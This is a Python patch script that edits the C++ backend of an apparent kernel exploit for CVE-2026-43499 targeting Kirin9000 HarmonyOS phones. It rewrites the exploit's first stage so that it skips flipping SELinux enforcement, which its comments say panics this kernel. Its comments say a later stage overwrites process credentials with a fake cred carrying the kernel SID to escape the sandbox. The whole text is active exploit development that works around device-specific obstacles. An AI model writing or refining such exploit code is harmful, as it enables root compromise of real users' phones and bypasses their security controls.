p = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = open(p, encoding='utf-8').read()

start = s.index('            Status selinux_ok = attack::check_selinux_off();')
end = s.index('            return StageResult::Continue;\n        }\n\n        /* Stage: process setup')

new_body = '''            Status selinux_ok = attack::check_selinux_off();
            if (selinux_ok) {
                pr_success("SELinux already permissive\\n");
                support::run_state::complete("w1a");
                support::run_state::complete("w1b");
                return StageResult::Continue;
            }
            /* NOP-AN00 / HarmonyOS 3.0: CONFIG_SECURITY_SELINUX_DEVELOP is off,
             * so get_selinux_enforcing() is `mov w0,#1; ret` and there is no
             * enforcing byte to flip.  A zero write through the PI primitive
             * also has to take the both-children-zero arm, which sends
             * __rb_erase_color() after a bogus parent and panics.  Skip W1
             * outright: the credential write in W2 is what lifts the sandbox
             * here, and the child gets the kernel SID with the fake cred. */
            pr_warning("W1 skipped: no writable selinux_enforcing on this kernel; "
                       "cred-SID only\\n");
            support::run_state::complete("w1a");
            support::run_state::complete("w1b");
            (void) timer_mark_dummy_unused();
'''
# keep the trailing 'return StageResult::Continue; }' that we cut around
s = s[:start] + new_body + s[end:]
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('w1() now skips the SELinux write entirely')
